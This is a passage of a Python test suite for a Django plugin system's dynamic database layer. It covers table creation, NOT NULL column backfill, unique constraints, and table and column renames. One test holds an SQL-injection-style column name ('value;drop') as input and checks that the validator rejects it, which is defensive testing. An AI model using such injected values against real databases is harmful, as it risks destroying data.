"""插件系统综合测试：动态数据库、迁移生成、热重载、生命周期、注册表与路由等契约。"""

import asyncio
import importlib.util
import io
import os
import subprocess
import sys
import json
import tempfile
import threading
import uuid
from django.test import TransactionTestCase
from unittest.mock import patch, MagicMock, AsyncMock, mock_open
from src.util.cache_keys import CACHE_KEY_PLUGIN_UNINSTALL
from src.tests.base import BaseTestCase, TransactionBaseTestCase
from src.apps.plugin.models import (
    Plugin,
    PluginPermissionDefinition,
    PluginSchemaVersion,
    PluginSettingDefinition,
)
from src.apps.plugin.base import BasePlugin, PluginContext
from src.apps.plugin.core.event_bus import EventBus, Event
from src.apps.plugin.core.registry import PluginRegistry
from src.apps.plugin.core.manager import plugin_manager


def perm_decl(permission, purpose=None, effect=None, required=True):
    """构造单条插件权限声明字典（测试辅助）。"""
    return {
        'permission': permission,
        'required': required,
        'purpose': purpose or {
            'zh-CN': f'测试用途: {permission}',
            'en': f'Test purpose: {permission}',
        },
        'effect': effect or {
            'zh-CN': f'测试影响: {permission}',
            'en': f'Test effect: {permission}',
        },
    }


def perm_decls(*permissions):
    """批量构造插件权限声明列表（测试辅助）。"""
    return [perm_decl(permission) for permission in permissions]


def _reset_singletons():
    """重置插件系统全部单例状态，保证用例之间互不污染。"""
    from src.apps.plugin.core.manager import PluginManager
    from src.apps.plugin.core.loader import PluginLoader
    from src.apps.plugin.core.registry import PluginRegistry
    from src.apps.plugin.core.event_bus import EventBus
    from src.apps.plugin.core.sandbox import PluginSandbox
    from src.apps.plugin.core.venv_manager import PluginVenvManager
    from src.apps.plugin.core.dynamic_ws_router import reset_dynamic_ws_router
    PluginManager.reset()
    PluginLoader.reset()
    PluginRegistry.reset()
    EventBus.reset()
    PluginSandbox.reset()
    PluginVenvManager.reset()
    reset_dynamic_ws_router()


class PluginDynamicDatabaseTests(TransactionTestCase):
    """插件动态数据库建表与补列行为测试。"""

    def test_ensure_model_table_adds_json_field_with_structured_default(self) -> None:
        """SQLite 补 JSON 字段时应使用结构化默认值并保留已有数据。"""
        from django.db import models

        from src.apps.plugin.core import database as plugin_database

        suffix = uuid.uuid4().hex[:8]
        table_name = plugin_database.normalize_plugin_table_name(
            'test-plugin',
            f'json_default_probe_{suffix}',
        )
        base_meta = type('Meta', (), {
            'app_label': 'plugin_dynamic_database_tests',
            'db_table': table_name,
            'managed': False,
        })
        extended_meta = type('Meta', (), {
            'app_label': 'plugin_dynamic_database_tests',
            'db_table': table_name,
            'managed': False,
        })
        base_model = type(
            f'PluginJsonDefaultBase{suffix}',
            (models.Model,),
            {
                '__module__': __name__,
                'name': models.CharField(max_length=64),
                'Meta': base_meta,
            },
        )
        extended_model = type(
            f'PluginJsonDefaultExtended{suffix}',
            (models.Model,),
            {
                '__module__': __name__,
                'name': models.CharField(max_length=64),
                'payload_json': plugin_database._field_from_definition(
                    'payload_json',
                    {'type': 'json', 'default': '[]'},
                ),
                'metadata_json': plugin_database._field_from_definition(
                    'metadata_json',
                    {'type': 'json', 'default': '{}'},
                ),
                'Meta': extended_meta,
            },
        )

        try:
            plugin_database.ensure_model_table(base_model)
            base_model.objects.create(name='existing-row')

            plugin_database.ensure_model_table(extended_model)

            stored = extended_model.objects.get(name='existing-row')
            self.assertEqual(stored.payload_json, [])
            self.assertEqual(stored.metadata_json, {})
        finally:
            if plugin_database._table_exists(table_name):
                with plugin_database.connection.schema_editor() as schema_editor:
                    schema_editor.delete_model(base_model)

    def test_ensure_model_table_treats_duplicate_column_as_idempotent(self):
        """动态模型补列遇到已存在列时应幂等继续。"""
        from src.apps.plugin.core import database as plugin_database

        suffix = uuid.uuid4().hex[:8]
        model_definition = {
            'name': f'DuplicateColumnProbe{suffix}',
            'table': f'duplicate_column_probe_{suffix}',
            'fields': {
                'value': {'type': 'int', 'null': True},
            },
        }
        model_class = plugin_database._create_dynamic_model('test-plugin', model_definition)
        plugin_database.ensure_model_table(model_class)
        table_name = model_class._meta.db_table
        full_columns = plugin_database._existing_columns(table_name)

        with patch(
            'src.apps.plugin.core.database._existing_columns',
            side_effect=[full_columns - {'value'}, full_columns],
        ):
            plugin_database.ensure_model_table(model_class)


class PluginMigrationGenerationTests(TransactionTestCase):
    """插件动态模型迁移生成与历史表结构演进测试。"""

    def test_dynamic_model_db_column_alias_preserves_existing_rows(self):
        """字段 db_column 别名指向既有列时不得新建列，且必须保留已有行数据。"""
        from django.db import models

        from src.apps.plugin.core import database as plugin_database

        suffix = uuid.uuid4().hex[:8]
        table = f'column_alias_probe_{suffix}'
        probe_plugin_id = f'alias_{suffix}'
        historical = plugin_database._create_dynamic_model(
            probe_plugin_id,
            plugin_database.normalize_database_models([{
                'name': 'HistoricalColumnAliasProbe',
                'table': table,
                'fields': {
                    'id': {'type': 'uuid', 'primary_key': True},
                    'storage_bytes': {'type': 'bigint', 'default': 0},
                },
            }])[0],
        )
        migrated = None
        try:
            plugin_database.ensure_model_table(historical)
            row_id = uuid.uuid4()
            historical.objects.create(id=row_id, storage_bytes=987654321)

            migrated = plugin_database._create_dynamic_model(
                probe_plugin_id,
                plugin_database.normalize_database_models([{
                    'name': 'CurrentColumnAliasProbe',
                    'table': table,
                    'fields': {
                        'id': {'type': 'uuid', 'primary_key': True},
                        'storage_logical_bytes': {
                            'type': 'bigint',
                            'default': 0,
                            'db_column': 'storage_bytes',
                        },
                    },
                }])[0],
            )
            plugin_database.ensure_model_table(migrated)

            field = migrated._meta.get_field('storage_logical_bytes')
            self.assertIs(type(field), models.BigIntegerField)
            self.assertEqual(field.column, 'storage_bytes')
            self.assertEqual(
                migrated.objects.get(id=row_id).storage_logical_bytes,
                987654321,
            )
            self.assertNotIn(
                'storage_logical_bytes',
                plugin_database._existing_columns(migrated._meta.db_table),
            )
        finally:
            model = migrated or historical
            if plugin_database._table_exists(model._meta.db_table):
                with plugin_database.connection.schema_editor() as schema_editor:
                    schema_editor.delete_model(model)

    def test_dynamic_model_rejects_unsafe_or_duplicate_db_columns(self):
        """危险的 db_column 声明与同表重复列名必须被拒绝。"""
        from src.apps.plugin.core import database as plugin_database

        with self.assertRaises(plugin_database.PluginDatabaseError):
            plugin_database.normalize_database_models([{
                'name': 'UnsafeColumn',
                'fields': {
                    'value': {'type': 'int', 'db_column': 'value;drop'},
                },
            }])
        with self.assertRaises(plugin_database.PluginDatabaseError):
            plugin_database.normalize_database_models([{
                'name': 'DuplicateColumn',
                'fields': {
                    'first': {'type': 'int', 'db_column': 'shared'},
                    'second': {'type': 'int', 'db_column': 'shared'},
                },
            }])

    def _probe_not_null_column(self, suffix, added_field, *, uuid_primary_key: bool = False):
        """构造「历史表缺 NOT NULL 列」的补列探针模型。

        Args:
            suffix: 表名后缀，保证测试间互不干扰。
            added_field: 待补字段的声明式定义（含 name/type/unique 等）。
            uuid_primary_key: 是否使用 UUID 主键（默认自增整数主键）。占位值
                以 SQLite ``rowid`` 为序号来源，两种主键都必须正确。
        """
        from django.db import models

        from src.apps.plugin.core import database as plugin_database

        field_name = added_field['name']
        table_name = plugin_database.normalize_plugin_table_name(
            'test-plugin',
            f'not_null_column_probe_{suffix}',
        )
        primary_key = (
            models.UUIDField(primary_key=True, default=uuid.uuid4, editable=False)
            if uuid_primary_key
            else models.AutoField(primary_key=True)
        )
        historical = type(
            f'PluginNotNullHistorical{suffix}',
            (models.Model,),
            {
                '__module__': __name__,
                'id': primary_key,
                'name': models.CharField(max_length=64),
                'Meta': type('Meta', (), {
                    'app_label': 'plugin_dynamic_database_tests',
                    'db_table': table_name,
                    'managed': False,
                }),
            },
        )
        current = type(
            f'PluginNotNullCurrent{suffix}',
            (models.Model,),
            {
                '__module__': __name__,
                'id': primary_key,
                'name': models.CharField(max_length=64),
                field_name: plugin_database._field_from_definition(
                    field_name,
                    {key: value for key, value in added_field.items() if key != 'name'},
                ),
                'Meta': type('Meta', (), {
                    'app_label': 'plugin_dynamic_database_tests',
                    'db_table': table_name,
                    'managed': False,
                }),
            },
        )
        return historical, current, table_name

    def _probe_not_null_unique_column(self, suffix):
        """构造「历史表缺 NOT NULL 唯一幂等列」的补列探针模型。"""
        return self._probe_not_null_column(suffix, {
            'name': 'idempotency_key',
            'type': 'str',
            'max_length': 128,
            'unique': True,
        })

    def test_ensure_model_table_adds_not_null_unique_column_without_losing_rows(self):
        """SQLite 补 NOT NULL 唯一列必须保留既有数据并落地唯一约束。"""
        from src.apps.plugin.core import database as plugin_database

        suffix = uuid.uuid4().hex[:8]
        historical, current, table_name = self._probe_not_null_unique_column(suffix)

        try:
            plugin_database.ensure_model_table(historical)
            historical.objects.create(name='existing-row')

            plugin_database.ensure_model_table(current)

            self.assertEqual(current.objects.count(), 1)
            self.assertEqual(current.objects.get(name='existing-row').name, 'existing-row')
            with plugin_database.connection.cursor() as cursor:
                constraints = plugin_database.connection.introspection.get_constraints(
                    cursor, table_name
                )
            self.assertTrue(
                any(
                    details.get('unique') is True
                    and tuple(details.get('columns') or ()) == ('idempotency_key',)
                    for details in constraints.values()
                ),
                f'缺少 idempotency_key 唯一约束: {constraints}',
            )
        finally:
            if plugin_database._table_exists(table_name):
                with plugin_database.connection.schema_editor() as schema_editor:
                    schema_editor.delete_model(current)

    def test_ensure_model_table_backfills_distinct_placeholder_idempotency_keys(self):
        """多行历史数据补列后必须得到互不相同且非空的占位幂等键。"""
        from src.apps.plugin.core import database as plugin_database

        suffix = uuid.uuid4().hex[:8]
        historical, current, table_name = self._probe_not_null_unique_column(suffix)

        try:
            plugin_database.ensure_model_table(historical)
            for index in range(4):
                historical.objects.create(name=f'row-{index}')

            plugin_database.ensure_model_table(current)

            keys = list(current.objects.values_list('idempotency_key', flat=True))
            self.assertEqual(len(keys), 4)
            self.assertEqual(len(set(keys)), 4)
            self.assertTrue(all(keys), '占位幂等键不得为空')
        finally:
            if plugin_database._table_exists(table_name):
                with plugin_database.connection.schema_editor() as schema_editor:
                    schema_editor.delete_model(current)

    def test_ensure_model_table_rejects_duplicate_idempotency_key_after_backfill(self):
        """补列后新写入仍必须遵守唯一约束，重复键要被拒绝。"""
        from django.db import IntegrityError

        from src.apps.plugin.core import database as plugin_database

        suffix = uuid.uuid4().hex[:8]
        historical, current, table_name = self._probe_not_null_unique_column(suffix)

        try:
            plugin_database.ensure_model_table(historical)
            historical.objects.create(name='legacy-row')
            plugin_database.ensure_model_table(current)

            current.objects.create(name='written-row', idempotency_key='explicit-key')
            with self.assertRaises(IntegrityError):
                current.objects.create(name='clashing-row', idempotency_key='explicit-key')
        finally:
            if plugin_database._table_exists(table_name):
                with plugin_database.connection.schema_editor() as schema_editor:
                    schema_editor.delete_model(current)

    def test_ensure_model_table_skips_prepare_when_column_already_present(self):
        """列已存在时不得重复补列（保证重复加载幂等）。"""
        from src.apps.plugin.core import database as plugin_database

        suffix = uuid.uuid4().hex[:8]
        historical, current, table_name = self._probe_not_null_unique_column(suffix)
        field = current._meta.get_field('idempotency_key')

        try:
            plugin_database.ensure_model_table(historical)
            plugin_database.ensure_model_table(current)
            existing = plugin_database._existing_columns(table_name)

            with plugin_database.connection.schema_editor() as schema_editor:
                prepared = plugin_database._prepare_sqlite_not_null_column(
                    schema_editor, current, field, existing,
                )
            self.assertFalse(prepared, '列已存在时不应再触发占位列路径')

            plugin_database.ensure_model_table(current)
            self.assertEqual(current.objects.count(), 0)
        finally:
            if plugin_database._table_exists(table_name):
                with plugin_database.connection.schema_editor() as schema_editor:
                    schema_editor.delete_model(current)

    def test_ensure_model_table_adds_not_null_column_without_unique(self):
        """NOT NULL 但非唯一、且无默认值的新增列同样不能丢数据。"""
        from src.apps.plugin.core import database as plugin_database

        suffix = uuid.uuid4().hex[:8]
        historical, current, table_name = self._probe_not_null_column(suffix, {
            'name': 'status', 'type': 'str', 'max_length': 64, 'index': True,
        })

        try:
            plugin_database.ensure_model_table(historical)
            historical.objects.create(name='existing-row')

            plugin_database.ensure_model_table(current)

            self.assertEqual(current.objects.count(), 1)
            row = current.objects.get(name='existing-row')
            self.assertEqual(row.name, 'existing-row')
            self.assertIsInstance(row.status, str)
            self.assertTrue(row.status, 'NOT NULL 字符串列必须被回填非空占位值')
        finally:
            if plugin_database._table_exists(table_name):
                with plugin_database.connection.schema_editor() as schema_editor:
                    schema_editor.delete_model(current)

    def test_ensure_model_table_backfills_typed_placeholder_values(self):
        """非字符串类型的 NOT NULL 列补列后必须得到类型合法的占位值。"""
        from decimal import Decimal

        from src.apps.plugin.core import database as plugin_database

        typed_cases = (
            ({'name': 'retry_count', 'type': 'int'}, int),
            ({'name': 'ratio', 'type': 'float'}, float),
            ({'name': 'event_at', 'type': 'datetime'}, object),
            ({'name': 'event_day', 'type': 'date'}, object),
            ({'name': 'token', 'type': 'uuid'}, object),
            ({'name': 'amount', 'type': 'decimal', 'max_digits': 18, 'decimal_places': 6}, Decimal),
            ({'name': 'payload', 'type': 'json'}, dict),
        )

        for added_field, expected_type in typed_cases:
            with self.subTest(field=added_field['name']):
                suffix = uuid.uuid4().hex[:8]
                historical, current, table_name = self._probe_not_null_column(suffix, added_field)
                field_name = added_field['name']
                try:
                    plugin_database.ensure_model_table(historical)
                    for index in range(3):
                        historical.objects.create(name=f'row-{index}')

                    plugin_database.ensure_model_table(current)

                    values = [
                        getattr(row, field_name) for row in current.objects.order_by('id')
                    ]
                    self.assertEqual(len(values), 3)
                    for value in values:
                        self.assertIsNotNone(value, f'{field_name} 占位值不得为空')
                        if expected_type is not object:
                            self.assertIsInstance(value, expected_type)
                    # 唯一列才要求互不相同；普通 NOT NULL 列只要求类型合法。
                    if added_field.get('unique'):
                        self.assertEqual(len(set(map(str, values))), 3)
                finally:
                    if plugin_database._table_exists(table_name):
                        with plugin_database.connection.schema_editor() as schema_editor:
                            schema_editor.delete_model(current)

    def test_ensure_model_table_backfills_typed_values_with_uuid_primary_key(self):
        """UUID 主键下各类型 NOT NULL 唯一列也必须得到类型合法的互异占位值。

        占位序号取自 SQLite ``rowid``（恒为整数），与声明主键类型无关；若实现
        误用主键文本做数值/日期推导，UUID 主键下会写出类型非法的数据或直接
        补列失败，本测试用于锁住该约束。
        """
        from decimal import Decimal
        from uuid import UUID

        from src.apps.plugin.core import database as plugin_database

        typed_cases = (
            ({'name': 'retry_count', 'type': 'int', 'unique': True}, int),
            ({'name': 'ratio', 'type': 'float', 'unique': True}, float),
            ({'name': 'event_at', 'type': 'datetime', 'unique': True}, object),
            ({'name': 'event_day', 'type': 'date', 'unique': True}, object),
            ({'name': 'token', 'type': 'uuid', 'unique': True}, UUID),
            ({'name': 'amount', 'type': 'decimal', 'max_digits': 18, 'decimal_places': 6, 'unique': True}, Decimal),
            ({'name': 'payload', 'type': 'json', 'unique': True}, dict),
            ({'name': 'idempotency_key', 'type': 'str', 'max_length': 128, 'unique': True}, str),
        )

        for added_field, expected_type in typed_cases:
            with self.subTest(field=added_field['name']):
                suffix = uuid.uuid4().hex[:8]
                historical, current, table_name = self._probe_not_null_column(
                    suffix, added_field, uuid_primary_key=True,
                )
                field_name = added_field['name']
                try:
                    plugin_database.ensure_model_table(historical)
                    for index in range(3):
                        historical.objects.create(name=f'row-{index}')

                    plugin_database.ensure_model_table(current)

                    values = [
                        getattr(row, field_name) for row in current.objects.order_by('name')
                    ]
                    self.assertEqual(len(values), 3)
                    for value in values:
                        self.assertIsNotNone(value, f'{field_name} 占位值不得为空')
                        self.assertIsInstance(value, expected_type)
                    serialized = [str(value) for value in values]
                    self.assertEqual(len(set(serialized)), 3, f'占位值必须互不相同: {serialized}')
                finally:
                    if plugin_database._table_exists(table_name):
                        with plugin_database.connection.schema_editor() as schema_editor:
                            schema_editor.delete_model(current)

    def test_ensure_model_table_backfill_respects_declared_width_bounds(self):
        """占位值不得超出字段声明的 max_length / max_digits，也不得溢出日期上限。"""
        from decimal import Decimal

        from src.apps.plugin.core import database as plugin_database

        bounded_cases = (
            ({'name': 'amount', 'type': 'decimal', 'max_digits': 4, 'decimal_places': 2, 'unique': True}, None),
            ({'name': 'amount', 'type': 'decimal', 'max_digits': 6, 'decimal_places': 0, 'unique': True}, None),
            ({'name': 'code', 'type': 'str', 'max_length': 8, 'unique': True}, 8),
            ({'name': 'code', 'type': 'str', 'max_length': 1, 'unique': True}, 1),
            ({'name': 'code', 'type': 'str', 'max_length': 24, 'unique': True}, 24),
            ({'name': 'event_at', 'type': 'datetime', 'unique': True}, None),
            ({'name': 'event_day', 'type': 'date', 'unique': True}, None),
        )

        for added_field, max_length in bounded_cases:
            with self.subTest(field=added_field['name'], max_length=added_field.get('max_length')):
                suffix = uuid.uuid4().hex[:8]
                historical, current, table_name = self._probe_not_null_column(
                    suffix, added_field, uuid_primary_key=True,
                )
                field_name = added_field['name']
                try:
                    plugin_database.ensure_model_table(historical)
                    for index in range(3):
                        historical.objects.create(name=f'row-{index}')

                    plugin_database.ensure_model_table(current)

                    values = [
                        getattr(row, field_name) for row in current.objects.order_by('name')
                    ]
                    self.assertEqual(len(values), 3)
                    for value in values:
                        self.assertIsNotNone(value, f'{field_name} 占位值不得为空')
                        if max_length is not None:
                            self.assertLessEqual(
                                len(str(value)), max_length,
                                f'{field_name} 占位值超出列宽: {value!r}',
                            )
                        if isinstance(value, Decimal):
                            # 读回成功即说明未超出 max_digits（否则 Django 抛
                            # decimal.InvalidOperation）。
                            self.assertIsInstance(value, Decimal)
                    serialized = [str(value) for value in values]
                    self.assertEqual(len(set(serialized)), 3, f'占位值必须互不相同: {serialized}')
                finally:
                    if plugin_database._table_exists(table_name):
                        with plugin_database.connection.schema_editor() as schema_editor:
                            schema_editor.delete_model(current)

    def test_ensure_model_table_adds_not_null_column_with_db_column_alias(self):
        """带 db_column 别名的 NOT NULL 唯一列补列必须落到别名列上。"""
        from django.db import models

        from src.apps.plugin.core import database as plugin_database

        suffix = uuid.uuid4().hex[:8]
        table_name = plugin_database.normalize_plugin_table_name(
            'test-plugin',
            f'not_null_alias_probe_{suffix}',
        )
        # 历史表已有字段 f1（列名 x），新增字段 x（列名 y）—— 字段名与既有列名
        # 交叉，曾是判据用错导致原始 bug 复现的场景。
        historical = type(
            f'PluginNotNullAliasHistorical{suffix}',
            (models.Model,),
            {
                '__module__': __name__,
                'name': models.CharField(max_length=64),
                'f1': models.CharField(max_length=32, db_column='x', null=True),
                'Meta': type('Meta', (), {
                    'app_label': 'plugin_dynamic_database_tests',
                    'db_table': table_name,
                    'managed': False,
                }),
            },
        )
        current = type(
            f'PluginNotNullAliasCurrent{suffix}',
            (models.Model,),
            {
                '__module__': __name__,
                'name': models.CharField(max_length=64),
                'f1': models.CharField(max_length=32, db_column='x', null=True),
                'x': plugin_database._field_from_definition(
                    'x', {'type': 'str', 'max_length': 64, 'unique': True, 'db_column': 'y'},
                ),
                'Meta': type('Meta', (), {
                    'app_label': 'plugin_dynamic_database_tests',
                    'db_table': table_name,
                    'managed': False,
                }),
            },
        )

        try:
            plugin_database.ensure_model_table(historical)
            historical.objects.create(name='existing-row', f1='value')

            plugin_database.ensure_model_table(current)

            row = current.objects.get(name='existing-row')
            self.assertEqual(row.f1, 'value')
            self.assertTrue(row.x, '别名列 y 必须被回填非空占位值')
            with plugin_database.connection.cursor() as cursor:
                columns = {
                    column.name
                    for column in plugin_database.connection.introspection.get_table_description(
                        cursor, table_name
                    )
                }
                constraints = plugin_database.connection.introspection.get_constraints(
                    cursor, table_name
                )
            self.assertIn('y', columns)
            self.assertTrue(
                any(
                    details.get('unique') is True
                    and tuple(details.get('columns') or ()) == ('y',)
                    for details in constraints.values()
                ),
                f'别名列 y 缺少唯一约束: {constraints}',
            )
        finally:
            if plugin_database._table_exists(table_name):
                with plugin_database.connection.schema_editor() as schema_editor:
                    schema_editor.delete_model(current)

    def test_ensure_model_table_preserves_declared_indexes_after_add_field(self):
        """补列后模型声明的复合索引必须保留（Django 重建表不应丢弃）。"""
        from src.apps.plugin.core import database as plugin_database

        suffix = uuid.uuid4().hex[:8]
        table_name = plugin_database.normalize_plugin_table_name(
            'test-plugin',
            f'not_null_index_probe_{suffix}',
        )
        definition = {
            'name': f'IndexProbeCurrent{suffix}',
            'table': f'not_null_index_probe_{suffix}',
            'fields': {
                'group': {'type': 'str', 'max_length': 32, 'index': True},
                'status': {'type': 'str', 'max_length': 32, 'index': True},
                'idempotency_key': {'type': 'str', 'max_length': 128, 'unique': True},
            },
            'indexes': [{'fields': ['group', 'status'], 'name': f'index_probe_group_status_idx{suffix}'}],
        }
        historical_definition = {
            'name': f'IndexProbeHistorical{suffix}',
            'table': f'not_null_index_probe_{suffix}',
            'fields': {
                'group': {'type': 'str', 'max_length': 32, 'index': True},
                'status': {'type': 'str', 'max_length': 32, 'index': True},
            },
        }
        historical = plugin_database._create_dynamic_model(
            'test-plugin',
            plugin_database.normalize_database_models([historical_definition])[0],
        )
        current = plugin_database._create_dynamic_model(
            'test-plugin',
            plugin_database.normalize_database_models([definition])[0],
        )

        try:
            plugin_database.ensure_model_table(historical)
            historical.objects.create(group='g1', status='s1')

            plugin_database.ensure_model_table(current)

            declared_index_names = {index.name for index in current._meta.indexes}
            self.assertTrue(declared_index_names, '探针模型必须声明复合索引')
            with plugin_database.connection.cursor() as cursor:
                constraints = plugin_database.connection.introspection.get_constraints(
                    cursor, table_name
                )
            index_names = {
                name for name, details in constraints.items() if details.get('index')
            }
            for index_name in declared_index_names:
                self.assertIn(index_name, index_names, f'复合索引 {index_name} 丢失: {index_names}')
            self.assertEqual(current.objects.count(), 1)
        finally:
            if plugin_database._table_exists(table_name):
                with plugin_database.connection.schema_editor() as schema_editor:
                    schema_editor.delete_model(current)

    def test_prepare_not_null_column_ignores_unsupported_field_kinds(self):
        """可空、带默认值、布尔等字段都不走占位回填路径。"""
        from django.db import models

        from src.apps.plugin.core import database as plugin_database

        suffix = uuid.uuid4().hex[:8]
        table_name = plugin_database.normalize_plugin_table_name(
            'test-plugin',
            f'not_null_guard_{suffix}',
        )
        model_class = type(
            f'PluginNotNullGuard{suffix}',
            (models.Model,),
            {
                '__module__': __name__,
                'name': models.CharField(max_length=64),
                'Meta': type('Meta', (), {
                    'app_label': 'plugin_dynamic_database_tests',
                    'db_table': table_name,
                    'managed': False,
                }),
            },
        )
        unsupported_fields = (
            plugin_database._field_from_definition(
                'nullable_unique', {'type': 'str', 'max_length': 64, 'null': True, 'unique': True},
            ),
            plugin_database._field_from_definition(
                'defaulted_unique', {'type': 'str', 'max_length': 64, 'unique': True, 'default': ''},
            ),
            plugin_database._field_from_definition(
                'not_unique', {'type': 'str', 'max_length': 64},
            ),
            # 布尔只有两个合法值，多行必然违反唯一约束，必须明确不支持。
            plugin_database._field_from_definition('flag', {'type': 'bool', 'unique': True}),
        )

        try:
            plugin_database.ensure_model_table(model_class)
            with plugin_database.connection.schema_editor() as schema_editor:
                for field in unsupported_fields:
                    with self.subTest(field=field.name):
                        self.assertFalse(
                            plugin_database._prepare_sqlite_not_null_column(
                                schema_editor, model_class, field, {'id', 'name'},
                            ),
                            f'{field.name} 不应触发占位回填',
                        )
        finally:
            if plugin_database._table_exists(table_name):
                with plugin_database.connection.schema_editor() as schema_editor:
                    schema_editor.delete_model(model_class)

    def test_ensure_model_table_renames_historical_model_preserving_rows(self):
        """声明 renamed_from 时必须原地改名旧表并保留全部行与字段值。"""
        from src.apps.plugin.core import database as plugin_database

        suffix = uuid.uuid4().hex[:8]
        old_table = plugin_database.normalize_plugin_table_name(
            'test-plugin', f'rename_probe_old_{suffix}',
        )
        new_table = plugin_database.normalize_plugin_table_name(
            'test-plugin', f'rename_probe_new_{suffix}',
        )
        historical_definition = {
            'name': f'RenameProbeHistorical{suffix}',
            'table': f'rename_probe_old_{suffix}',
            'fields': {
                'name': {'type': 'str', 'max_length': 64},
                'note': {'type': 'str', 'max_length': 64, 'null': True},
            },
        }
        current_definition = {
            'name': f'RenameProbeCurrent{suffix}',
            'table': f'rename_probe_new_{suffix}',
            'renamed_from': {
                'name': f'RenameProbeHistorical{suffix}',
                'table': f'rename_probe_old_{suffix}',
            },
            'fields': {
                'name': {'type': 'str', 'max_length': 64},
                'note': {'type': 'str', 'max_length': 64, 'null': True},
            },
        }
        historical = plugin_database._create_dynamic_model(
            'test-plugin',
            plugin_database.normalize_database_models([historical_definition])[0],
        )
        current = plugin_database._create_dynamic_model(
            'test-plugin',
            plugin_database.normalize_database_models([current_definition])[0],
        )

        try:
            plugin_database.ensure_model_table(historical)
            historical.objects.create(name='kept-row', note='kept-note')

            plugin_database.ensure_model_table(current)

            self.assertFalse(plugin_database._table_exists(old_table), '旧表名不得残留')
            self.assertTrue(plugin_database._table_exists(new_table), '新表名必须已建立')
            stored = current.objects.get(name='kept-row')
            self.assertEqual(stored.note, 'kept-note', '改名后字段值必须完整保留')

            # 幂等重入：新表已存在、旧表消失时不得再次改名或报错。
            plugin_database.ensure_model_table(current)
            self.assertEqual(current.objects.filter(name='kept-row').count(), 1)
        finally:
            for table in (old_table, new_table):
                if plugin_database._table_exists(table):
                    with plugin_database.connection.schema_editor() as schema_editor:
                        schema_editor.delete_model(current)

    def test_ensure_model_table_rejects_ambiguous_model_rename(self):
        """新旧表同时存在时必须拒绝，避免静默丢弃任一分支的数据。"""
        from src.apps.plugin.core import database as plugin_database

        suffix = uuid.uuid4().hex[:8]
        old_table = plugin_database.normalize_plugin_table_name(
            'test-plugin', f'rename_conflict_old_{suffix}',
        )
        new_table = plugin_database.normalize_plugin_table_name(
            'test-plugin', f'rename_conflict_new_{suffix}',
        )
        fields = {'name': {'type': 'str', 'max_length': 64}}
        historical = plugin_database._create_dynamic_model(
            'test-plugin',
            plugin_database.normalize_database_models([{
                'name': f'RenameConflictHistorical{suffix}',
                'table': f'rename_conflict_old_{suffix}',
                'fields': fields,
            }])[0],
        )
        current = plugin_database._create_dynamic_model(
            'test-plugin',
            plugin_database.normalize_database_models([{
                'name': f'RenameConflictCurrent{suffix}',
                'table': f'rename_conflict_new_{suffix}',
                'renamed_from': {
                    'name': f'RenameConflictHistorical{suffix}',
                    'table': f'rename_conflict_old_{suffix}',
                },
                'fields': fields,
            }])[0],
        )

        try:
            plugin_database.ensure_model_table(historical)
            # 首次同步完成改名，旧表消失。
            plugin_database.ensure_model_table(current)
            self.assertFalse(plugin_database._table_exists(old_table))
            # 重建旧表，制造新旧并存的歧义状态。
            plugin_database.ensure_model_table(historical)
            self.assertTrue(plugin_database._table_exists(old_table))
            with self.assertRaises(plugin_database.PluginDatabaseError):
                plugin_database.ensure_model_table(current)
            self.assertTrue(plugin_database._table_exists(old_table))
            self.assertTrue(plugin_database._table_exists(new_table))
        finally:
            for table in (old_table, new_table):
                if plugin_database._table_exists(table):
                    with plugin_database.connection.schema_editor() as schema_editor:
                        schema_editor.delete_model(current)

    def test_field_rename_preserves_existing_values(self):
        """字段级 renamed_from 必须原地改列并保留历史值。"""
        from django.db import models

        from src.apps.plugin.core import database as plugin_database

        suffix = uuid.uuid4().hex[:8]
        table_name = plugin_database.normalize_plugin_table_name(
            'test-plugin', f'rename_field_probe_{suffix}',
        )
        historical = type(
            f'RenameFieldHistorical{suffix}',
            (models.Model,),
            {
                '__module__': __name__,
                'name': models.CharField(max_length=64),
                'legacy_value': models.CharField(max_length=64, null=True),
                'Meta': type('Meta', (), {
                    'app_label': 'plugin_dynamic_database_tests',
                    'db_table': table_name,
                    'managed': False,
                }),
            },
        )
        current = type(
            f'RenameFieldCurrent{suffix}',
            (models.Model,),
            {
                '__module__': __name__,
                'name': models.CharField(max_length=64),
                'renamed_value': plugin_database._field_from_definition(
                    'renamed_value',
                    {'type': 'str', 'max_length': 64, 'null': True, 'renamed_from': 'legacy_value'},
                ),
                'Meta': type('Meta', (), {
                    'app_label': 'plugin_dynamic_database_tests',
                    'db_table': table_name,
                    'managed': False,
                }),
            },
        )

        try:
            plugin_database.ensure_model_table(historical)
            historical.objects.create(name='row', legacy_value='kept')

            plugin_database.ensure_model_table(current)

            columns = plugin_database._existing_columns(table_name)
            self.assertNotIn('legacy_value', columns, '旧列名不得残留')
            self.assertIn('renamed_value', columns)
            self.assertEqual(current.objects.get(name='row').renamed_value, 'kept')
        finally:
            if plugin_database._table_exists(table_name):
                with plugin_database.connection.schema_editor() as schema_editor:
                    schema_editor.delete_model(current)

    def test_prepare_not_null_column_is_noop_on_non_sqlite(self):
        """非 SQLite 后端必须完全跳过占位回填路径。"""
        from unittest.mock import patch

        from src.apps.plugin.core import database as plugin_database

        suffix = uuid.uuid4().hex[:8]
        historical, current, table_name = self._probe_not_null_unique_column(suffix)
        field = current._meta.get_field('idempotency_key')

        try:
            plugin_database.ensure_model_table(historical)
            with plugin_database.connection.schema_editor() as schema_editor:
                with patch.object(plugin_database.connection, 'vendor', 'postgresql'):
                    prepared = plugin_database._prepare_sqlite_not_null_column(
                        schema_editor, current, field, {'id', 'name'},
                    )
            self.assertFalse(prepared, '非 SQLite 后端不得触发占位回填')
            columns = plugin_database._existing_columns(table_name)
            self.assertNotIn('idempotency_key', columns, '非 SQLite 路径不得产生任何 DDL')
        finally:
            if plugin_database._table_exists(table_name):
                with plugin_database.connection.schema_editor() as schema_editor:
                    schema_editor.delete_model(historical)

    def test_placeholder_prefix_respects_field_max_length(self):
        """占位键前缀必须按字段 max_length 截断，不得超出列宽。"""
        from django.db import models

        from src.apps.plugin.core import database as plugin_database

        suffix = uuid.uuid4().hex[:8]
        table_name = plugin_database.normalize_plugin_table_name(
            'test-plugin', f'placeholder_prefix_probe_{suffix}',
        )
        model_class = type(
            f'PluginPlaceholderPrefix{suffix}',
            (models.Model,),
            {
                '__module__': __name__,
                'name': models.CharField(max_length=64),
                'Meta': type('Meta', (), {
                    'app_label': 'plugin_dynamic_database_tests',
                    'db_table': table_name,
                    'managed': False,
                }),
            },
        )
        # rowid 最长为 int64 的 19 位十进制；前缀必须为其让出空间。
